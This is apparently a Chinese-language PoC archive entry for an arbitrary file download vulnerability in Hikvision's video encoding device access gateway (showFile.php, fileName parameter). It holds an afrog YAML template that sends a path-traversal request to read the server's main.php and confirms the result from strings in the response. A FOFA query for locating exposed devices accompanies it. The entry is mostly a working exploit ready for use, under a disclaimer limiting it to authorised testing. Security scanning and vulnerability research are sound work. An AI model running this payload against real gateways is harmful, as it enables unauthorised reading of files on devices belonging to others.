---
title: 'hikvision-showfile-file-read: HIKVISION 视频编码设备接入网关 showFile.php 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: HIKVISION视频编码设备接入网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-showfile-file-read.yaml
biupoc_url: https://poc.biu.life/ti/M-0K9-fWNPft-k8sPNOKJDMZO0xKSDzewdBTLD0JfOtfyLBj9jFM-HbHe-UkCf7vhI5brIKKc60vKRcJvcTjeOPqSqJ2q3ON88rlGzKHmSDkd23w_lJfGPqiFvEFss9N1z4Zjfd4Qe2Ad-xqWRAhgVoADkosiGT_m7KymFMl9ISOu_Y
references:
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20showFile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION-%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://zhuanlan.zhihu.com/p/625500374
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://www.saury.net/poc-navigation
- https://qkl.seebug.org/vuldb/ssvid-91763
- https://www.ddpoc.com/DVB-2021-2532.html
- https://cn-sec.com/archives/3896157.html
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%24DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
---

# hikvision-showfile-file-read: HIKVISION 视频编码设备接入网关 showFile.php 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M-0K9-fWNPft-k8sPNOKJDMZO0xKSDzewdBTLD0JfOtfyLBj9jFM-HbHe-UkCf7vhI5brIKKc60vKRcJvcTjeOPqSqJ2q3ON88rlGzKHmSDkd23w_lJfGPqiFvEFss9N1z4Zjfd4Qe2Ad-xqWRAhgVoADkosiGT_m7KymFMl9ISOu_Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HIKVISION视频编码设备接入网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

海康威视视频接入网关系统在页面/serverLog/showFile.php的参数fileName存在任意文件下载漏洞fofa: title="视频编码设备接入网关"

## PoC

```yaml
id: hikvision-showfile-file-read

info:
  name: HIKVISION 视频编码设备接入网关 showFile.php 任意文件下载漏洞
  author: zan8in
  severity: high
  description: |-
    海康威视视频接入网关系统在页面/serverLog/showFile.php的参数fileName存在任意文件下载漏洞
    fofa: title="视频编码设备接入网关"
  tags: hikvision,showfile,file-read
  created: 2024/01/17

rules:
  r0:
    request:
      method: GET
      path: /serverLog/showFile.php?fileName=../web/html/main.php
    expression: response.status == 200 && response.body.bcontains(b'$_SERVER[\'HTTP_HOST\'];') && response.body.bcontains(b'$_POST[\'userName\'];')
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-showfile-file-read-hikvision-视频编码设备接入网关-showfile-php-任意文件下载漏洞.yaml`](../../pocs/2025/2025_hikvision-showfile-file-read-hikvision-视频编码设备接入网关-showfile-php-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-showfile-file-read.yaml
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20showFile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION-%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://zhuanlan.zhihu.com/p/625500374
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://www.saury.net/poc-navigation
- https://qkl.seebug.org/vuldb/ssvid-91763
- https://www.ddpoc.com/DVB-2021-2532.html
- https://cn-sec.com/archives/3896157.html
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%24DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
